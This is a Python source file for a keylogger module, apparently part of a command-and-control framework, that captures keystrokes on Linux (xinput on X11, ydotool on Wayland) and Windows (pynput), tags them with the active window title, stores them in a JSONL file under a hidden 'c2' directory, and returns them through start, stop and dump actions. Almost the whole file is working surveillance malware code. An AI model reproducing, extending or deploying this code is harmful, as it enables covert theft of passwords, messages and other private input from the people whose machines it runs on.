"""
Keylogger Module - Keystroke capture with real-time persistence.
Linux: xinput test (X11) or wtype/ydotool (Wayland), persists to JSONL file
Windows: pyWinhook or pynput if available
"""
import asyncio
import json
import os
import platform
import re
import subprocess
import threading
import time
from pathlib import Path
from typing import Any, Dict

# Linux keycode → name mapping (US QWERTY subset)
_KEY_NAMES = {
    9: "ESC", 10: "1", 11: "2", 12: "3", 13: "4", 14: "5",
    15: "6", 16: "7", 17: "8", 18: "9", 19: "0", 20: "-",
    21: "=", 22: "BACKSPACE", 23: "TAB", 24: "q", 25: "w",
    26: "e", 27: "r", 28: "t", 29: "y", 30: "u", 31: "i",
    32: "o", 33: "p", 34: "[", 35: "]", 36: "ENTER",
    37: "LCTRL", 38: "a", 39: "s", 40: "d", 41: "f",
    42: "g", 43: "h", 44: "j", 45: "k", 46: "l",
    47: ";", 48: "'", 49: "`", 50: "LSHIFT", 51: "\\",
    52: "z", 53: "x", 54: "c", 55: "v", 56: "b",
    57: "n", 58: "m", 59: ",", 60: ".", 61: "/",
    62: "RSHIFT", 63: "KP_*", 64: "LALT", 65: "SPACE",
    66: "CAPS", 67: "F1", 68: "F2", 69: "F3", 70: "F4",
    71: "F5", 72: "F6", 73: "F7", 74: "F8", 75: "F9",
    76: "F10", 77: "NUM_LOCK", 78: "SCROLL_LOCK",
    79: "KP_7", 80: "KP_8", 81: "KP_9", 82: "KP_-",
    83: "KP_4", 84: "KP_5", 85: "KP_6", 86: "KP_+",
    87: "KP_1", 88: "KP_2", 89: "KP_3", 90: "KP_0",
    91: "KP_.", 92: "F11", 93: "F12",
    94: "KP_ENTER", 95: "RCTRL", 96: "KP_/",
    97: "PRTSC", 98: "RALT", 99: "F13",
}

# Global state
_state = {
    "running": False,
    "thread": None,
    "stop_event": None,
    "log_path": None,
    "keys": [],
    "method": None,
}


def _get_log_path() -> Path:
    root = Path.home() / ".local" / "share" / "c2" / "keylogger"
    root.mkdir(parents=True, exist_ok=True)
    return root / "events.jsonl"


def _get_display_server() -> str:
    """Detect X11 vs Wayland."""
    wayland = os.environ.get("WAYLAND_DISPLAY")
    x11 = os.environ.get("DISPLAY")
    if wayland:
        return "wayland"
    if x11:
        return "x11"
    return "unknown"


def _find_keyboard_device() -> str:
    """Find keyboard device via xinput (X11 only)."""
    try:
        result = subprocess.run(["xinput", "list"], capture_output=True, text=True, timeout=5)
        for line in result.stdout.splitlines():
            if "keyboard" in line.lower():
                m = re.search(r"id=(\d+)", line)
                if m:
                    return m.group(1)
    except Exception:
        pass
    return None


def _keycode_to_name(keycode: int) -> str:
    return _KEY_NAMES.get(int(keycode), f"KEY_{keycode}")


def _get_active_window_linux() -> str:
    """Get active window title (X11 xdotool or Wayland)."""
    try:
        if _get_display_server() == "x11":
            r = subprocess.run(["xdotool", "getactivewindow", "getwindowname"],
                               capture_output=True, text=True, timeout=2)
            if r.returncode == 0:
                return r.stdout.strip()[:80]
    except Exception:
        pass
    return ""


def _capture_loop_x11(log_path, stop_event):
    """Capture keystrokes using xinput test (X11)."""
    keys = []
    try:
        dev_id = _find_keyboard_device()
        if not dev_id:
            _state["running"] = False
            return

        proc = subprocess.Popen(
            ["xinput", "test", dev_id],
            stdout=subprocess.PIPE,
            stderr=subprocess.DEVNULL,
            text=True,
            bufsize=1,
        )

        while not stop_event.is_set():
            line = proc.stdout.readline()
            if not line:
                break
            line = line.strip()
            if "key press" in line:
                parts = line.split()
                if len(parts) >= 3:
                    keycode = parts[2]
                    key_name = _keycode_to_name(keycode)
                    window = _get_active_window_linux()
                    entry = {
                        "timestamp": time.time(),
                        "key": key_name,
                        "keycode": int(keycode),
                        "window": window,
                    }
                    keys.append(entry)
                    _state["keys"] = keys
                    with open(log_path, "a") as f:
                        f.write(json.dumps(entry) + "\n")

        proc.terminate()
        proc.wait(timeout=2)
    except Exception:
        pass


def _capture_loop_wayland(log_path, stop_event):
    """Capture keystrokes via ydotool (Wayland)."""
    keys = []
    try:
        # ydotool records all input events via uinput
        proc = subprocess.Popen(
            ["ydotool", "record", "-o", "/dev/stdout"],
            stdout=subprocess.PIPE,
            stderr=subprocess.DEVNULL,
            text=True,
            bufsize=1,
        )

        while not stop_event.is_set():
            line = proc.stdout.readline()
            if not line:
                break
            line = line.strip()
            # ydotool format: KEY_A down / KEY_A up
            if "down" in line:
                key_name = line.split()[0].replace("KEY_", "")
                entry = {
                    "timestamp": time.time(),
                    "key": key_name,
                    "keycode": 0,
                    "window": "",
                }
                keys.append(entry)
                _state["keys"] = keys
                with open(log_path, "a") as f:
                    f.write(json.dumps(entry) + "\n")

        proc.terminate()
        proc.wait(timeout=2)
    except Exception:
        pass


async def _keylogger_linux(action: str, params: Dict[str, Any] = None) -> Dict[str, Any]:
    global _state
    params = params or {}

    if action == "start":
        if _state["running"]:
            return {"success": False, "error": "Keylogger already running"}

        log_path = _get_log_path()
        stop_event = threading.Event()
        server = _get_display_server()

        if server == "wayland":
            # Check if ydotool is available
            try:
                subprocess.run(["ydotool", "--version"], capture_output=True, timeout=2)
                capture_fn = _capture_loop_wayland
                method = "Wayland ydotool"
            except (FileNotFoundError, subprocess.TimeoutExpired):
                return {"success": False, "error": "Wayland detected but ydotool not installed (pip install ydotool)"}
        elif server == "x11":
            if not _find_keyboard_device():
                return {"success": False, "error": "No keyboard device found via xinput"}
            capture_fn = _capture_loop_x11
            method = "X11 xinput"
        else:
            return {"success": False, "error": "No display server detected (DISPLAY or WAYLAND_DISPLAY)"}

        _state["running"] = True
        _state["stop_event"] = stop_event
        _state["log_path"] = log_path
        _state["keys"] = []
        _state["method"] = method
        _state["thread"] = threading.Thread(
            target=capture_fn,
            args=(log_path, stop_event),
            daemon=True,
        )
        _state["thread"].start()

        return {
            "success": True,
            "method": method,
            "log_path": str(log_path),
            "status": "Capturing keystrokes",
        }

    elif action == "stop":
        if not _state["running"]:
            return {"success": False, "error": "Keylogger not running"}
        _state["stop_event"].set()
        if _state["thread"]:
            _state["thread"].join(timeout=2)
        count = len(_state["keys"])
        _state["running"] = False
        return {
            "success": True,
            "keys_captured": count,
            "log_path": str(_state["log_path"]),
            "method": _state["method"],
        }

    elif action == "dump":
        log_path = _state.get("log_path") or _get_log_path()
        keys = []
        if log_path.exists():
            with open(log_path) as f:
                for line in f:
                    line = line.strip()
                    if line:
                        try:
                            keys.append(json.loads(line))
                        except Exception:
                            pass
        return {
            "success": True,
            "keys": keys[-200:],
            "count": len(keys),
            "path": str(log_path),
        }

    return {"success": False, "error": f"Unknown action: {action}"}


async def _keylogger_windows(action: str) -> Dict[str, Any]:
    """Windows keylogger using pynput or pyWinhook."""
    if action == "start":
        try:
            from pynput import keyboard
            log_path = _get_log_path()

            def on_press(key):
                try:
                    name = key.name or str(key)
                except AttributeError:
                    name = str(key)
                entry = {"timestamp": time.time(), "key": name, "keycode": 0, "window": ""}
                with open(log_path, "a") as f:
                    f.write(json.dumps(entry) + "\n")

            listener = keyboard.Listener(on_press=on_press)
            listener.start()
            _state["thread"] = listener
            _state["running"] = True
            _state["log_path"] = log_path
            _state["method"] = "pynput"
            return {"success": True, "method": "pynput", "log_path": str(log_path)}
        except ImportError:
            return {"success": False, "error": "pynput not installed (pip install pynput)"}
    elif action == "stop":
        if _state.get("thread"):
            _state["thread"].stop()
        _state["running"] = False
        return {"success": True, "keys_captured": len(_state["keys"])}
    return {"success": False, "error": f"Unknown action: {action}"}


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Entry point for the keylogger module."""
    params = params or {}
    action = str(params.get("action", "start")).lower()
    system = platform.system().lower()

    if system == "linux":
        return await _keylogger_linux(action, params)
    elif system == "windows":
        return await _keylogger_windows(action)
    return {"success": False, "error": f"Unsupported platform: {system}"}
